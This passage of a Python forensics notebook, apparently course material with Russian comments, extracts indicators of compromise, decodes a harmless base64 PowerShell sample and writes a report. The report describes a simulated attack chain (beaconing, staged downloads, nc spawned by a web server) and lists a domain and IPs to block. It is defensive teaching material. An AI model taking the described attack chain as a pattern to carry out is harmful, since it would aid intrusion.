    iocs = {k: sorted(set(re.findall(p, text))) for k, p in IOC_PATTERNS.items()}
    iocs["keywords"] = [k for k in SUSP_KEYWORDS if k in text.lower()]
    return iocs


script_iocs = extract_iocs(ps_clean)
print(json.dumps(script_iocs, ensure_ascii=False, indent=2))


# Base64 в PowerShell: powershell -EncodedCommand <base64>, UTF-16LE
def decode_ps_b64(s):
    return base64.b64decode(s).decode("utf-16le")


sample_b64 = base64.b64encode('Write-Host "encoded training sample"'.encode("utf-16le")).decode()
print("base64:", sample_b64)
print("decoded:", decode_ps_b64(sample_b64))
assert decode_ps_b64(sample_b64) == 'Write-Host "encoded training sample"'


# ============================================================
# Этап 3. Итог: отчёт, csv/json, выводы
# ============================================================
dns_minute = dns.groupby("minute").size().rename("dns_requests").reset_index()
dns_minute.to_csv(os.path.join(OUT, "dns_timeline.csv"), index=False)

report = {
    "source": {
        "provided_dump": provided,
        "training_pcap": {
            "pcap": os.path.join("data", "training2.pcap"),
            "packets": int(len(pk)),
            "generator": "учебный генератор ноутбука курса (struct, TEST-NET, *.test)",
            "pyshark_used": bool(used_pyshark),
        },
        "process_data": "демо-набор курса (аналог вывода Volatility pslist/netscan)",
    },
    "method": "pyshark/tshark + pandas; запасной путь — мини-парсер pcap/pcapng на чистом Python",
    "artifacts": {
        "processes_suspicious": suspicious_procs.to_dict(orient="records"),
        "connections_suspicious": susp_socks.to_dict(orient="records"),
        "domains": summary.reset_index().to_dict(orient="records"),
        "downloaded_files": files_report,
    },
    "iocs_from_script": script_iocs,
    "conclusions": (
        "ПРЕДОСТАВЛЕННЫЙ ДАМП (dhcp_provided.pcapng): корректный полный обмен DORA — "
        "Discover/Offer/Request/ACK, клиент MAC 00:0b:82:01:fc:42 получил адрес 192.168.0.10 "
        "от сервера 192.168.0.1, аренда 3600 с, транзакции связаны по XID (0x3d1d, 0x3d1e), "
        "отклики сервера ~0.3 мс. Аномалий нет. Примечание: клиент просил параметры mask/router/DNS/NTP "
        "(param request list 1,3,6,42), но сервер DNS-сервер (опция 6) и маршрутизатор (опция 3) не выдал — "
        "DNS-запросов в дампе нет, поэтому по этому дампу артефакт «DNS-запросы» пуст; "
        "он показан на учебном pcap. "
        "УЧЕБНЫЙ ДАМП (training2.pcap): хост 10.0.0.15 регулярно (пачкой каждые ~3 секунды) слал "
        "DGA-подобные поддомены на cdn-sync.test — похоже на C2/beaconing. По HTTP скачаны "
        "stage2.ps1 (обфусцированный PowerShell) и module.dll (сигнатура MZ). Из-под веб-сервера "
        "запущены sh/nc, есть процесс из /tmp/.x (мнимое имя kworker) с внешним соединением на "
        "нестандартный порт 8080 — цепочка веб-эксплуатация -> загрузка staged-полезной нагрузки -> C2."
    ),
    "recommendations": (
        "Предоставленный дамп: ничего блокировать не требуется, обмен штатный; зафиксировать "
        "соответствие MAC<->IP<->сервер как базу для будущих сравнений (DHCP fingerprinting). "
        "Учебный дамп: заблокировать домен cdn-sync.test и IP 203.0.113.50, 198.51.100.23; сохранить "
        "извлечённые образцы с SHA-256 для песочницы; проверить веб-сервер apache2 на вектор "
        "эксплуатации; включить детальное логирование DNS для хоста 10.0.0.15."
    ),
}


def _jsonable(o):
    if hasattr(o, "isoformat"):
        return o.isoformat()
    if hasattr(o, "item"):
        return o.item()
    return str(o)


with open(os.path.join(OUT, "report.json"), "w", encoding="utf-8") as f:
    json.dump(report, f, ensure_ascii=False, indent=2, default=_jsonable)

iocs = {
    "ips": sorted(set(
        summary[summary.suspicious].index.tolist() and []  # домены — отдельно
        + [c["RADDR"] for c in report["artifacts"]["connections_suspicious"]]
        + script_iocs["ipv4"]
    )),
    "domains": [d for d in summary[summary.suspicious].index.tolist()] + ["cdn-sync.test"],
    "files": [f["sha256"] for f in files_report],
    "notes": report["conclusions"],
}
iocs["domains"] = sorted(set(iocs["domains"]))
iocs["ips"] = sorted(set(iocs["ips"]))
with open(os.path.join(OUT, "iocs.json"), "w", encoding="utf-8") as f:
    json.dump(iocs, f, ensure_ascii=False, indent=2)

print("\n=== ИТОГ ===")
print(json.dumps(iocs, ensure_ascii=False, indent=2))
print("\nСохранено:")
for root, _, files in os.walk(OUT):
    for fn in sorted(files):
        print(" ", os.path.relpath(os.path.join(root, fn), BASE))
for root, _, files in os.walk(EXTRACTED):
    for fn in sorted(files):
        print(" ", os.path.relpath(os.path.join(root, fn), BASE))
